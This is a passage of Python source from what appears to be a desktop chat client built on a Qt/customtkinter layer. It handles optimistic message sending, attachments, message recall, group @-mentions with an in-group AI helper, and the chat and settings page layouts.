    def _apply_options(self, options):
        super()._apply_options(options)
        if "text" in options or "font" in options:
            metrics = self.fontMetrics()
            previous_width = self._line_width
            self._line_width = min(self.maximumWidth(), max(
                (metrics.horizontalAdvance(line) + 2 for line in self.text().splitlines()), default=2))
            # A streamed or edited reply can gain lines without a resize event.
            self._wrapped_height = (self.heightForWidth(min(self.width(), self._line_width))
                                    if previous_width and self.width() > 0 else 0)
            self.updateGeometry()

    def sizeHint(self):
        width = self._line_width
        if not width:
            return super().sizeHint()
        return QSize(width, max(self.minimumHeight(), self._wrapped_height or self.heightForWidth(width)))

    def minimumSizeHint(self):
        return QSize(1, self.fontMetrics().height() + 6)

    def resizeEvent(self, event):
        super().resizeEvent(event)
        width = event.size().width()
        if width != event.oldSize().width() and width > 0:
            # Message rows have fixed vertical policies, so publish the new wrapped
            # height when the conversation pane is resized.
            self._wrapped_height = self.heightForWidth(width)
            self.updateGeometry()


def _pack_chat_bubble_content(bubble, content, horizontal=16, vertical=10):
    """为气泡建立真实 Qt 内容边距，避免短文本被压成椭圆。"""
    _set_pack_content_margins(
        bubble, left=horizontal, top=vertical, right=horizontal, bottom=vertical)
    content.pack()


# 桌面审阅：乐观消息先进入目标会话的 pending 表；服务器确认后按 id 接入 widgets，失败行保留给用户识别。
def render_optimistic_message(cache_key, content_type, msg, media_url=""):
    """消息先在本地出现；服务端确认前在气泡左侧显示旋转小圈。"""
    local_id = uuid.uuid4().hex
    cache = get_chat_cache(cache_key)
    row_frame = customtkinter.CTkFrame(cache["host"], fg_color="transparent")
    row_frame.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Fixed)
    row_frame.pack(fill="x", pady=5)
    msg_container = customtkinter.CTkFrame(row_frame, fg_color="transparent")
    msg_container.setSizePolicy(QSizePolicy.Policy.Preferred, QSizePolicy.Policy.Fixed)
    msg_container.pack(side="right", padx=10)
    customtkinter.CTkLabel(msg_container, text=CURRENT_NICKNAME, font=("Microsoft YaHei", 10),
                           text_color=COLOR_TEXT_SUB).pack(anchor="e", padx=8, pady=(0, 2))
    message_line = customtkinter.CTkFrame(msg_container, fg_color="transparent")
    message_line.setSizePolicy(QSizePolicy.Policy.Preferred, QSizePolicy.Policy.Fixed)
    message_line.pack(anchor="e")
    spinner = customtkinter.CTkLabel(message_line, text="◜", width=20, height=20,
                                     text_color=COLOR_BLUE_BTN, font=("Arial", 15, "bold"))
    spinner.pack(side="left", padx=(0, 5))
    bubble = customtkinter.CTkFrame(message_line, fg_color=_soft_theme_tint(COLOR_BLUE_BTN), corner_radius=12,
                                    border_width=1, border_color=COLOR_BORDER)
    bubble.setSizePolicy(QSizePolicy.Policy.Preferred, QSizePolicy.Policy.Fixed)
    bubble.pack(side="left")
    if content_type == "image" and media_url:
        body = customtkinter.CTkLabel(bubble, text="图片加载中...", text_color=COLOR_TEXT_SUB,
                                      width=220, height=140)
        _pack_chat_bubble_content(bubble, body, 8, 8)
        set_chat_image(body, media_url)
    else:
        body = ChatTextLabel(bubble, text=msg, text_color=COLOR_TEXT_MAIN, font=FONT_MAIN)
        _pack_chat_bubble_content(bubble, body)
    info = {"row": row_frame, "bubble": bubble, "spinner": spinner, "body": body, "type": content_type,
            "status": "sending", "server_id": ""}
    cache["rows"].append(row_frame)
    cache["pending"][local_id] = info
    _animate_sending_spinner(cache_key, local_id)
    if cache_key == active_chat_cache_key:
        chat_scroll.after_idle(lambda: refresh_chat_scroll_region(scroll_to_bottom=True))
    return local_id


# 桌面审阅：把临时行关联服务器消息 id 以避免下一轮重复展示；旧服务端无 id 时删除临时行并等待拉取重建。
def mark_optimistic_sent(cache_key, local_id, server_message):
    cache = chat_view_cache.get(cache_key)
    info = cache.get("pending", {}).pop(local_id, None) if cache else None
    if not info:
        return
    info["status"] = "sent"
    spinner = info.get("spinner")
    if spinner and spinner.winfo_exists():
        spinner.destroy()
        if cache_key == active_chat_cache_key:
            root.after_idle(lambda: refresh_chat_scroll_region(scroll_to_bottom=True))
    server_id = str((server_message or {}).get("id") or "")
    if server_id:
        info["server_id"] = server_id
        info["digest"] = _chat_message_digest(server_message)
        cache["widgets"][server_id] = info
        target_type, target = cache_key.split(":", 1)
        bind_desktop_recall(info["bubble"], server_message, target, target_type)
    else:
        # 旧服务端没有消息编号时无法去重，只移除本地临时行并让拉取结果接管。
        row = info.get("row")
        if row in cache["rows"]:
            cache["rows"].remove(row)
        if row and row.winfo_exists():
            row.destroy()


def mark_optimistic_failed(cache_key, local_id):
    cache = chat_view_cache.get(cache_key)
    info = cache.get("pending", {}).get(local_id) if cache else None
    if not info:
        return
    info["status"] = "failed"
    spinner = info.get("spinner")
    if spinner and spinner.winfo_exists():
        spinner.configure(text="!", text_color="#EF4444", font=("Arial", 14, "bold"))


# 桌面审阅：进入本函数时捕获接收方、类型、发送账号与缓存键；发送锁只串行化 HTTP 请求，不提供服务端幂等键。
def send_chat_payload(content_type="text", msg="", media_url="", share_data=None, mentions=None, done=None):
    # 好友与群聊共用发送入口。点击时就确定类型、目标、会话和缓存键，
    # 不能等 HTTP 请求完成再从当前聊天窗口取值。附件上传本身是另一阶段。
    if not active_chat_friend_phone:
        return
    if not desktop_feature_enabled("send_messages"):
        show_inline_status(social_status_lbl, "发送消息暂未开放", True)
        return
    target_id, target_type = active_chat_friend_phone, active_chat_type
    session = DESKTOP_SESSION
    cache_key = chat_cache_key(target_id, target_type)
    payload = {
        "sender": CURRENT_PHONE,
        "receiver": target_id,
        "target_id": target_id,
        "target_type": target_type,
        "content_type": content_type,
        "msg": msg,
        "media_url": media_url,
        "share_data": share_data,
        "mentions": mentions or []
    }
    local_id = render_optimistic_message(cache_key, content_type, msg, media_url)

    def _task():
        try:
            with chat_send_lock:
                response = requests.post(f"{DESKTOP_API_URL}/api/send_msg", json=payload, timeout=10)
            data = _json_response(response, "发送失败")
            if data.get("status") != "success":
                raise RuntimeError(data.get("msg", "发送失败"))
            def _sent():
                if DESKTOP_SESSION is not session:
                    return
                message = data.get("message") or {}
                if desktop_personalization is not None and content_type == "text":
                    desktop_personalization.observe_chat(target_type, target_id, [message], confirmed=True)
                # Confirmed attachment rows need the server metadata and the save action.
                if content_type in ("audio", "video", "file") and message.get("attachment"):
                    mark_optimistic_sent(cache_key, local_id, {})
                else:
                    mark_optimistic_sent(cache_key, local_id, message)
                if done:
                    done(data)
                if active_chat_friend_phone == target_id and active_chat_type == target_type:
                    threading.Thread(target=net_pull_messages, daemon=True).start()
            root.after(0, _sent)
        except Exception as exc:
            root.after(0, lambda error=str(exc): [mark_optimistic_failed(cache_key, local_id),
                                                  show_inline_status(social_status_lbl, error, True)]
                       if DESKTOP_SESSION is session else None)

    threading.Thread(target=_task, daemon=True).start()


def choose_chat_attachment():
    if not active_chat_friend_phone:
        show_inline_status(social_status_lbl, "请先选择好友或群聊", True)
        return
    menu = QMenu(root)
    labels = {"image": "图片", "audio": "音频", "video": "视频", "file": "文件"}
    available = {menu.addAction(labels[kind]): kind for kind in MEDIA_CHOICES
                 if all(desktop_feature_enabled(key) for key in chat_upload_flags(kind))}
    if not available:
        show_inline_status(social_status_lbl, "附件功能暂未开放", True)
        menu.deleteLater()
        return
    kind = available.get(menu.exec(QCursor.pos()))
    menu.deleteLater()
    if not kind:
        return
    phone, session = CURRENT_PHONE, DESKTOP_SESSION
    target, target_type = active_chat_friend_phone, active_chat_type
    title, filters = MEDIA_CHOICES[kind]
    path, _ = QFileDialog.getOpenFileName(root, title, "", filters)
    if not path or DESKTOP_SESSION is not session:
        return
    if not all(desktop_feature_enabled(key) for key in chat_upload_flags(kind, Path(path).name)):
        show_inline_status(social_status_lbl, "此类附件暂未开放", True)
        return
    show_inline_status(social_status_lbl, f"正在上传{labels[kind]}…", clear_after=0)

    def send(result):
        if DESKTOP_SESSION is not session:
            return
        if (target, target_type) != (active_chat_friend_phone, active_chat_type):
            show_inline_status(social_status_lbl, "会话已切换，附件未发送，请在原会话重试", True)
            return
        msg = Path(path).name if kind == "file" else f"[{labels[kind]}]"
        send_chat_payload(kind, msg=msg, media_url=result["media_url"],
                          done=lambda _: show_inline_status(social_status_lbl, "附件已发送"))

    def upload():
        try:
            result = upload_chat_media(DESKTOP_API_URL, phone, target, target_type, kind, path)
            root.after(0, lambda: send(result))
        except (OSError, ValueError, RuntimeError, requests.RequestException) as exc:
            root.after(0, lambda error=str(exc): show_inline_status(social_status_lbl, error, True)
                       if DESKTOP_SESSION is session else None)

    threading.Thread(target=upload, daemon=True).start()


def save_desktop_attachment(message):
    phone, session = CURRENT_PHONE, DESKTOP_SESSION
    name = attachment_filename(message.get("attachment"))
    path, _ = QFileDialog.getSaveFileName(root, "保存聊天附件", name, "所有文件 (*)")
    if not path or DESKTOP_SESSION is not session:
        return
    show_inline_status(social_status_lbl, "正在下载附件…", clear_after=0)

    def status(text, error=False):
        if DESKTOP_SESSION is session:
            show_inline_status(social_status_lbl, text, error)

    def download():
        try:
            save_chat_attachment(DESKTOP_API_URL, phone, message.get("media_url"), path,
                                 still_current=lambda: DESKTOP_SESSION is session)
            root.after(0, lambda: status("附件已保存"))
        except (OSError, ValueError, RuntimeError, requests.RequestException) as exc:
            root.after(0, lambda error=str(exc): status(error, True))

    threading.Thread(target=download, daemon=True).start()


def recall_desktop_message(message, target, target_type):
    session = DESKTOP_SESSION
    phone = CURRENT_PHONE
    request = desktop_request_for(phone, session)

    def finish(error=""):
        if DESKTOP_SESSION is not session or (target, target_type) != (active_chat_friend_phone, active_chat_type):
            return
        if error:
            show_inline_status(social_status_lbl, error, True)
        else:
            threading.Thread(target=net_pull_messages, daemon=True).start()

    def work():
        try:
            response = request("POST", "/api/recall_message", json={"phone": phone, "target_id": target,
                               "target_type": target_type, "message_id": str(message["id"])})
            reply = _json_response(response, "撤回失败")
            if reply.get("status") != "success":
                raise RuntimeError(str(reply.get("msg") or "撤回失败"))
            root.after(0, finish)
        except (requests.RequestException, ValueError, RuntimeError) as exc:
            root.after(0, lambda error=str(exc): finish(error))

    threading.Thread(target=work, daemon=True).start()


def bind_desktop_recall(bubble, message, target, target_type):
    if message.get("sender") != CURRENT_PHONE or not message.get("id") or message.get("type") == "recalled":
        return

    def menu_at(position):
        if not desktop_feature_enabled("send_messages"):
            return
        menu = QMenu(bubble)
        recall = menu.addAction("撤回消息")
        if menu.exec(bubble.mapToGlobal(position)) is recall:
            recall_desktop_message(message, target, target_type)
        menu.deleteLater()

    bubble.setContextMenuPolicy(Qt.ContextMenuPolicy.CustomContextMenu)
    bubble.customContextMenuRequested.connect(menu_at)


def extract_group_mentions(message):
    if active_chat_type != "group":
        return [], False
    mentioned = []
    name = (active_group_info or {}).get("ai_name") or "小基米"
    ai_mentioned = bool(re.search(rf"@{re.escape(name)}(?:\s|$|[，。！？,.!?：:])", message))
    for member in (active_group_info or {}).get("member_details", []):
        phone = str(member.get("phone") or "")
        nickname = str(member.get("nickname") or phone)
        if phone == "__jimi_ai__" or member.get("is_ai"):
            continue
        if phone != CURRENT_PHONE and (f"@{nickname}" in message or f"@{phone}" in message):
            mentioned.append(phone)
    return list(dict.fromkeys(mentioned)), ai_mentioned


# 桌面审阅：成员选择器展示缓存详情；摘要列表未提供成员时需要显式补取，昵称最终还要解析成账号而不是作为权限依据。
def _render_mention_picker_members(members):
    for child in mention_picker_frame.winfo_children():
        child.destroy()
    valid_members = [member for member in (members or []) if isinstance(member, dict)]
    if not valid_members:
        customtkinter.CTkLabel(mention_picker_frame, text="暂无可 @ 的群成员", font=FONT_SUB,
                               text_color=COLOR_TEXT_SUB).grid(
            row=0, column=0, columnspan=4, padx=10, pady=10, sticky="ew")
    else:
        for index, member in enumerate(valid_members):
            nickname = str(member.get("nickname") or member.get("phone") or "成员")
            customtkinter.CTkButton(mention_picker_frame, text=f"@{nickname}", height=30, corner_radius=8,
                                    fg_color=COLOR_INPUT_BG, hover_color=COLOR_HOVER_SURFACE,
                                    text_color=COLOR_BLUE_BTN, border_width=1, border_color=COLOR_BORDER,
                                    command=lambda name=nickname: insert_chat_mention(name)).grid(
                row=index // 4, column=index % 4, padx=4, pady=4, sticky="ew")
    for column in range(4):
        mention_picker_frame.grid_columnconfigure(column, weight=1)
    if not mention_picker_frame.winfo_manager():
        mention_picker_frame.pack(side="bottom", fill="x", padx=15, pady=(0, 4), before=chat_bottom)


def _render_mention_picker_loading():
    for child in mention_picker_frame.winfo_children():
        child.destroy()
    customtkinter.CTkLabel(mention_picker_frame, text="正在读取群成员...", font=FONT_SUB,
                           text_color=COLOR_TEXT_SUB).grid(
        row=0, column=0, padx=10, pady=10, sticky="ew")
    mention_picker_frame.grid_columnconfigure(0, weight=1)
    if not mention_picker_frame.winfo_manager():
        mention_picker_frame.pack(side="bottom", fill="x", padx=15, pady=(0, 4), before=chat_bottom)


def _apply_group_details(group_id, group):
    global active_group_info
    cache_key = str(group_id)
    group_detail_cache[cache_key] = group
    if active_chat_type != "group" or str(active_chat_friend_phone) != cache_key:
        return
    merged = dict(active_group_info or {})
    merged.update(group)
    active_group_info = merged
    if mention_picker_frame.winfo_manager():
        _render_mention_picker_members(merged.get("member_details", []))


def _group_details_failed(group_id, error):
    if (active_chat_type == "group" and str(active_chat_friend_phone) == str(group_id)
            and mention_picker_frame.winfo_manager()
            and "member_details" not in (active_group_info or {})):
        mention_picker_frame.pack_forget()
        show_inline_status(social_status_lbl, f"群成员读取失败：{error}", True)


def _request_group_details(group_id, on_success, on_error):
    phone, session = CURRENT_PHONE, DESKTOP_SESSION
    request = desktop_request_for(phone, session)

    def _task():
        try:
            response = request("POST", "/api/group_info", json={"phone": phone, "group_id": group_id}, timeout=8)
            data = _json_response(response, "读取群成员失败")
            if data.get("status") != "success":
                raise RuntimeError(data.get("msg", "读取群成员失败"))
            group = data.get("group") or {}
            if not isinstance(group, dict) or not isinstance(group.get("member_details"), list):
                raise RuntimeError("服务端没有返回群成员详情")
            after_desktop_session(session, lambda: on_success(group))
        except (requests.RequestException, RuntimeError, ValueError, TypeError, OSError) as exc:
            after_desktop_session(session, lambda message=str(exc): on_error(message))

    threading.Thread(target=_task, daemon=True).start()


def load_group_details(group_id):
    cache_key = str(group_id or "")
    if not cache_key or cache_key in group_detail_loading:
        return
    group_detail_loading.add(cache_key)

    def loaded(group):
        group_detail_loading.discard(cache_key)
        _apply_group_details(group_id, group)

    def failed(message):
        group_detail_loading.discard(cache_key)
        _group_details_failed(group_id, message)

    _request_group_details(group_id, loaded, failed)


def open_mention_picker():
    if active_chat_type != "group":
        show_inline_status(social_status_lbl, "@ 功能只在群聊中使用", True)
        return
    if mention_picker_frame.winfo_manager():
        mention_picker_frame.pack_forget()
        return
    details = (active_group_info or {}).get("member_details")
    if details is None:
        _render_mention_picker_loading()
        load_group_details(active_chat_friend_phone)
    else:
        _render_mention_picker_members(details)


def insert_chat_mention(nickname):
    current = chat_input_box.get()
    spacer = "" if not current or current.endswith(" ") else " "
    chat_input_box.insert("end", f"{spacer}@{nickname} ")
    chat_input_box.focus_set()
    mention_picker_frame.pack_forget()


def trigger_group_ai(prompt, group_id, message_id):
    session, phone = DESKTOP_SESSION, CURRENT_PHONE
    request = desktop_request_for(phone, session)

    def finish(error=""):
        if DESKTOP_SESSION is session and active_chat_type == "group" and active_chat_friend_phone == group_id:
            if error:
                show_inline_status(social_status_lbl, error, True)
            else:
                threading.Thread(target=net_pull_messages, daemon=True).start()

    def work():
        try:
            response = request("POST", "/api/group_ai_ask", json={
                "requester": phone, "group_id": group_id, "prompt": prompt,
                "source_message_id": message_id, "request_id": uuid.uuid4().hex,
            }, timeout=(5, 100))
            data = _json_response(response, "小基米暂时无法回答")
            if data.get("status") != "success":
                raise RuntimeError(data.get("msg") or "小基米暂时无法回答")
            root.after(0, finish)
        except (RuntimeError, ValueError, OSError, requests.RequestException) as exc:
            root.after(0, lambda error=str(exc): finish(error))
    threading.Thread(target=work, daemon=True).start()


# 桌面审阅：聊天页只构建一份联系人列表和会话宿主；选择好友/群时切换缓存容器，轮询逻辑在下方独立维护。
def build_social_frame():
    global friend_scroll, chat_scroll, chat_input_box, chat_friend_lbl, active_chat_friend_phone, active_chat_friend_nickname
    global chat_menu_btn, social_status_lbl, chat_mention_btn, mention_picker_frame, chat_bottom, group_add_btn
    active_chat_friend_phone = None
    active_chat_friend_nickname = None

    splitter = QSplitter(Qt.Orientation.Horizontal, social_frame)
    splitter.setChildrenCollapsible(False)
    splitter.setHandleWidth(8)
    layout = QHBoxLayout(social_frame)
    layout.setContentsMargins(14, 16, 14, 16)
    layout.addWidget(splitter)

    # Keep the logical parents for theme updates while Qt owns the resizable panes.
    left_pane = customtkinter.CTkFrame(social_frame, fg_color="transparent")
    left_pane.setMinimumWidth(170)
    _set_pack_content_margins(left_pane, top=6, bottom=2, left=0, right=0)
    splitter.addWidget(left_pane)
    left_pane.show()

    title_row = customtkinter.CTkFrame(left_pane, fg_color="transparent")
    _set_pack_content_margins(title_row, left=10, right=4)
    title_row.pack(fill="x", pady=(0, 10))
    customtkinter.CTkLabel(title_row, text="通讯录", font=FONT_TITLE, text_color=COLOR_TEXT_MAIN,
                           anchor="w").pack(side="left", fill="x", expand=True)
    group_add_btn = customtkinter.CTkButton(
        title_row, text="+", width=36, height=36, corner_radius=9,
        font=("Arial", 20, "bold"), fg_color=COLOR_BLUE_BTN,
        hover_color=COLOR_BLUE_HOVER,
        command=lambda: open_group_creator(group_add_btn))
    group_add_btn.pack(side="right")

    add_frame = customtkinter.CTkFrame(left_pane, fg_color="transparent")
    add_frame.pack(fill="x", pady=5)
    add_phone_entry = customtkinter.CTkEntry(add_frame, placeholder_text="搜索用户...", height=36, corner_radius=8,
                                             border_width=1, border_color=COLOR_BORDER, fg_color=COLOR_BG_BASE)
    add_phone_entry.pack(side="left", fill="x", expand=True)

    def net_add_friend():
        t = add_phone_entry.get().strip()
        if not t: return

        def _add_task():
            try:
                requests.post(f"{DESKTOP_API_URL}/api/add_friend", json={"my_phone": CURRENT_PHONE, "friend_phone": t},
                              timeout=5)
                root.after(0, lambda: [add_phone_entry.delete(0, "end"), refresh_friends_list()])
            except:
                pass

        threading.Thread(target=_add_task, daemon=True).start()

    customtkinter.CTkButton(add_frame, text="添加", width=48, height=36, corner_radius=8, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER, command=net_add_friend).pack(
        side="right", padx=(8, 0))

    friend_scroll = customtkinter.CTkScrollableFrame(left_pane, fg_color="transparent")
    friend_scroll.pack(fill="both", expand=True, pady=10)

    right_pane = customtkinter.CTkFrame(social_frame, fg_color=COLOR_BG_BASE, corner_radius=12, border_width=1,
                                        border_color=COLOR_BORDER)
    right_pane.setMinimumWidth(300)
    splitter.addWidget(right_pane)
    right_pane.show()
    splitter.setStretchFactor(0, 0)
    splitter.setStretchFactor(1, 1)
    splitter.setSizes([220, 520])
    splitter.handle(1).setToolTip("拖动调整通讯录宽度")

    # 关键修复：自顶向下，先锁定顶部 Header 和底部 Input，最后分配中间的 Scroll
    chat_header = customtkinter.CTkFrame(right_pane, height=55, fg_color="transparent", border_width=0)
    _set_pack_content_margins(chat_header, left=18, right=18)
    chat_header.pack(side="top", fill="x", padx=20, pady=(10, 0))
    chat_friend_lbl = customtkinter.CTkLabel(chat_header, text="未选择通信目标", font=("Microsoft YaHei", 16, "bold"),
                                             text_color=COLOR_TEXT_MAIN)
    chat_friend_lbl.pack(side="left")
    chat_menu_btn = customtkinter.CTkButton(chat_header, text="群设置", width=72, height=34, corner_radius=10,
                                            fg_color="transparent", hover_color=COLOR_HOVER_SURFACE,
                                            text_color=COLOR_BLUE_BTN, font=("Microsoft YaHei", 11, "bold"),
                                            border_width=1, border_color=COLOR_BORDER,
                                            command=open_group_info)

    # 先装载底部输入区，确保不被挤出屏幕外
    chat_bottom = customtkinter.CTkFrame(right_pane, height=60, fg_color="transparent")
    _set_pack_content_margins(chat_bottom, left=18, right=18)
    chat_bottom.pack(side="bottom", fill="x", padx=15, pady=15)

    chat_mention_btn = customtkinter.CTkButton(chat_bottom, text="@", width=40, height=40, corner_radius=8,
                                               font=("Arial", 17, "bold"), fg_color="transparent",
                                               hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_BLUE_BTN,
                                               border_width=1, border_color=COLOR_BORDER,
                                               command=open_mention_picker)
    attachment_button = customtkinter.CTkButton(
        chat_bottom, text="附件", width=54, height=40, corner_radius=8, font=FONT_BTN,
        fg_color="transparent", hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_BLUE_BTN,
        border_width=1, border_color=COLOR_BORDER, command=choose_chat_attachment)
    attachment_button.pack(side="left", padx=(0, 8))
    desktop_feature_widgets.append(("send_messages", attachment_button))
    chat_input_box = customtkinter.CTkEntry(chat_bottom, placeholder_text="输入内容...", height=40, corner_radius=8,
                                            border_width=1, border_color=COLOR_BORDER, fg_color=COLOR_INPUT_BG,
                                            font=FONT_MAIN)
    chat_input_box.pack(side="left", fill="x", expand=True, padx=(0, 15))

    mention_picker_frame = customtkinter.CTkFrame(right_pane, fg_color=COLOR_MUTED_SURFACE, corner_radius=10,
                                                   border_width=1, border_color=COLOR_BORDER)

    # 最后装载中间的滑动区，填满剩余空间
    chat_scroll = customtkinter.CTkScrollableFrame(right_pane, fg_color="transparent")
    chat_scroll.pack(side="top", fill="both", expand=True, padx=10, pady=5)

    def net_send_msg(e=None):
        if not active_chat_friend_phone: return
        msg = chat_input_box.get().strip()
        if not msg: return
        if not desktop_feature_enabled("send_messages"):
            show_inline_status(social_status_lbl, "发送消息暂未开放", True)
            return

        mentions, ai_mentioned = extract_group_mentions(msg)
        group_id = active_chat_friend_phone if active_chat_type == "group" else ""
        chat_input_box.delete(0, "end")
        mention_picker_frame.pack_forget()

        def _sent(result):
            if ai_mentioned and not result.get("group_ai_handled") and desktop_feature_enabled("group_assistant"):
                trigger_group_ai(msg, group_id, str((result.get("message") or {}).get("id") or ""))

        send_chat_payload("text", msg=msg, mentions=mentions, done=_sent)

    customtkinter.CTkButton(chat_bottom, text="发送", width=70, height=40, corner_radius=8, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER, command=net_send_msg).pack(
        side="right")
    chat_input_box.bind("<Return>", net_send_msg)
    social_status_lbl = customtkinter.CTkLabel(right_pane, text="", font=FONT_SUB, height=18)
    social_status_lbl.pack(side="bottom", fill="x", padx=20, before=chat_bottom)


# 桌面审阅：保留的旧设置整页构建器；show_main_app 实际调用下方 build_mine_frame 和独立账号/外观页。
def _legacy_build_mine_frame():
    global nickname_lbl, mine_status_lbl
    customtkinter.CTkLabel(mine_frame, text="设置", font=FONT_TITLE, text_color=COLOR_TEXT_MAIN).pack(pady=(40, 5))
    mine_status_lbl = customtkinter.CTkLabel(mine_frame, text="", font=FONT_SUB, height=20)
    mine_status_lbl.pack(pady=(0, 5))

    def show_mine_msg(msg, is_error=False):
        color = "#EF4444" if is_error else "#10B981"
        mine_status_lbl.configure(text=msg, text_color=color)
        root.after(3000, lambda: mine_status_lbl.configure(text=""))

    info_card = customtkinter.CTkFrame(mine_frame, fg_color=COLOR_BG_BASE, corner_radius=12, border_width=1,
                                       border_color=COLOR_BORDER)
    info_card.pack(fill="x", padx=40, pady=10)
    nickname_lbl = customtkinter.CTkLabel(info_card, text=f"账户: {CURRENT_NICKNAME}",
                                          font=("Microsoft YaHei", 20, "bold"), text_color=COLOR_TEXT_MAIN)
    nickname_lbl.pack(pady=(25, 5))
    customtkinter.CTkLabel(info_card, text=f"账号: {CURRENT_PHONE}", font=FONT_MAIN, text_color=COLOR_TEXT_SUB).pack(
        pady=(0, 25))

    footer = customtkinter.CTkFrame(mine_frame, fg_color="transparent")
    footer.pack(side="bottom", pady=(4, 18))
    customtkinter.CTkLabel(footer, text=f"版本号 {BUILTIN_APP_VERSION}", font=("Microsoft YaHei", 11),
                           text_color="#9CA3AF").pack()
    brand_badge = customtkinter.CTkFrame(footer, fg_color="#EFF6FF", corner_radius=10)
    brand_badge.pack(pady=(4, 0))
    customtkinter.CTkLabel(
        brand_badge,
        text="JIMI  ·  基米数科",
        font=("Microsoft YaHei", 10, "bold"),
        text_color=COLOR_BLUE_BTN,
        height=20
    ).pack(padx=10)

    settings_scroll = customtkinter.CTkScrollableFrame(mine_frame, fg_color="transparent")
    settings_scroll.pack(fill="both", expand=True, padx=30, pady=10)

    name_card = customtkinter.CTkFrame(settings_scroll, fg_color=COLOR_BG_BASE, corner_radius=12, border_width=1,
                                       border_color=COLOR_BORDER)
    name_card.pack(fill="x", pady=10, padx=5)
    customtkinter.CTkLabel(name_card, text="修改昵称", font=FONT_BTN, text_color=COLOR_TEXT_MAIN).pack(anchor="w",
                                                                                                       padx=20,
                                                                                                       pady=(20, 0))

    name_input_layout = customtkinter.CTkFrame(name_card, fg_color="transparent")
    name_input_layout.pack(fill="x", padx=20, pady=15)
    entry_new_name = customtkinter.CTkEntry(name_input_layout, placeholder_text="键入新名称...", height=40,
                                            corner_radius=8, font=FONT_MAIN, fg_color=COLOR_WHITE, border_width=1,
                                            border_color=COLOR_BORDER, text_color=COLOR_TEXT_MAIN)
    entry_new_name.pack(side="left", fill="x", expand=True, padx=(0, 15))

    def do_change_nickname():
        new_name = entry_new_name.get().strip()
        if not new_name:
            show_mine_msg("网名不能为空", is_error=True)
            return

        def _task():
            try:
                resp = requests.post(f"{DESKTOP_API_URL}/api/change_nickname",
                                     json={"phone": CURRENT_PHONE, "new_nickname": new_name}, timeout=5).json()
                if resp.get("status") == "success":
                    global CURRENT_NICKNAME
                    CURRENT_NICKNAME = new_name
                    root.after(0, lambda: [nickname_lbl.configure(text=f"账户: {CURRENT_NICKNAME}"),
                                           entry_new_name.delete(0, "end"), show_mine_msg("名称信息更新成功")])
                else:
                    root.after(0, lambda: show_mine_msg(f"{resp.get('msg')}", is_error=True))
            except Exception:
                root.after(0, lambda: show_mine_msg("网络阻断，请检查网络", is_error=True))

        threading.Thread(target=_task, daemon=True).start()

    customtkinter.CTkButton(name_input_layout, text="应用", width=80, height=40, corner_radius=8, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER, command=do_change_nickname).pack(
        side="right")

    pwd_card = customtkinter.CTkFrame(settings_scroll, fg_color=COLOR_BG_BASE, corner_radius=12, border_width=1,
                                      border_color=COLOR_BORDER)
    pwd_card.pack(fill="x", pady=10, padx=5)
    customtkinter.CTkLabel(pwd_card, text="修改密码", font=FONT_BTN, text_color=COLOR_TEXT_MAIN).pack(anchor="w",
                                                                                                      padx=20,
                                                                                                      pady=(20, 0))

    pwd_input_layout = customtkinter.CTkFrame(pwd_card, fg_color="transparent")
    pwd_input_layout.pack(fill="x", padx=20, pady=15)
    entry_old_pwd = customtkinter.CTkEntry(pwd_input_layout, placeholder_text="当前密码", show="*", width=150,
                                           height=40, corner_radius=8, font=FONT_MAIN, fg_color=COLOR_WHITE,
                                           border_width=1, border_color=COLOR_BORDER, text_color=COLOR_TEXT_MAIN)
    entry_old_pwd.pack(side="left", padx=(0, 15))
    entry_new_pwd = customtkinter.CTkEntry(pwd_input_layout, placeholder_text="新设密码", show="*", width=150,
                                           height=40, corner_radius=8, font=FONT_MAIN, fg_color=COLOR_WHITE,
                                           border_width=1, border_color=COLOR_BORDER, text_color=COLOR_TEXT_MAIN)
    entry_new_pwd.pack(side="left", fill="x", expand=True, padx=(0, 15))

    def do_change_password():
        old_pwd = entry_old_pwd.get().strip()
        new_pwd = entry_new_pwd.get().strip()
        if not old_pwd or not new_pwd:
            show_mine_msg("密码不能为空", is_error=True)
            return

        def changed():
            entry_old_pwd.delete(0, "end")
            entry_new_pwd.delete(0, "end")
            show_mine_msg("安全密钥更新成功")
        change_desktop_password(old_pwd, new_pwd, changed, lambda msg: show_mine_msg(msg, is_error=True))

    customtkinter.CTkButton(pwd_input_layout, text="提交", width=80, height=40, corner_radius=8, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER, command=do_change_password).pack(
        side="right")

    action_card = customtkinter.CTkFrame(settings_scroll, fg_color="transparent")
    action_card.pack(fill="x", pady=(20, 10))

    customtkinter.CTkButton(action_card, text="退出账号", width=220, height=44, corner_radius=8, font=FONT_BTN,
                            fg_color=COLOR_BG_BASE, hover_color="#E5E7EB", text_color=COLOR_TEXT_MAIN, border_width=1,
                            border_color=COLOR_BORDER, command=logout_from_account).pack(pady=(0, 15))
    customtkinter.CTkButton(action_card, text="注销账户", width=220, height=44, corner_radius=8, font=FONT_BTN,
                            fg_color="transparent", border_width=1, border_color="#EF4444", text_color="#EF4444",
                            hover_color=COLOR_DANGER_HOVER, command=lambda: show_delete_account_card(settings_scroll, entry_old_pwd)).pack(pady=0)


# 新设置架构：设置页只显示一级菜单，具体功能全部进入应用内页面。
# 桌面审阅：当前设置主页仅提供入口卡片，记录来源控件供详情形变返回；账号操作由 build_account_frame 绑定。
def build_mine_frame():
    global settings_entry_cards, settings_entry_buttons, edition_switch_title, edition_switch_card
    settings_entry_cards = {}
    settings_entry_buttons = {}
    _set_pack_content_margins(mine_frame, left=48, top=0, right=48, bottom=0)
    customtkinter.CTkLabel(mine_frame, text="我的", font=("Microsoft YaHei", 29, "bold"),
                           text_color=COLOR_TEXT_MAIN).pack(
        anchor="w", padx=40, pady=(24, 10))
    menu = customtkinter.CTkScrollableFrame(mine_frame, fg_color="transparent")
    menu.pack(fill="both", expand=True, padx=40)
    menu.setVerticalScrollBarPolicy(Qt.ScrollBarPolicy.ScrollBarAlwaysOff)
    profile = customtkinter.CTkFrame(menu, fg_color=COLOR_CARD_GLASS, corner_radius=24,
                                     border_color=COLOR_BORDER, border_width=1)
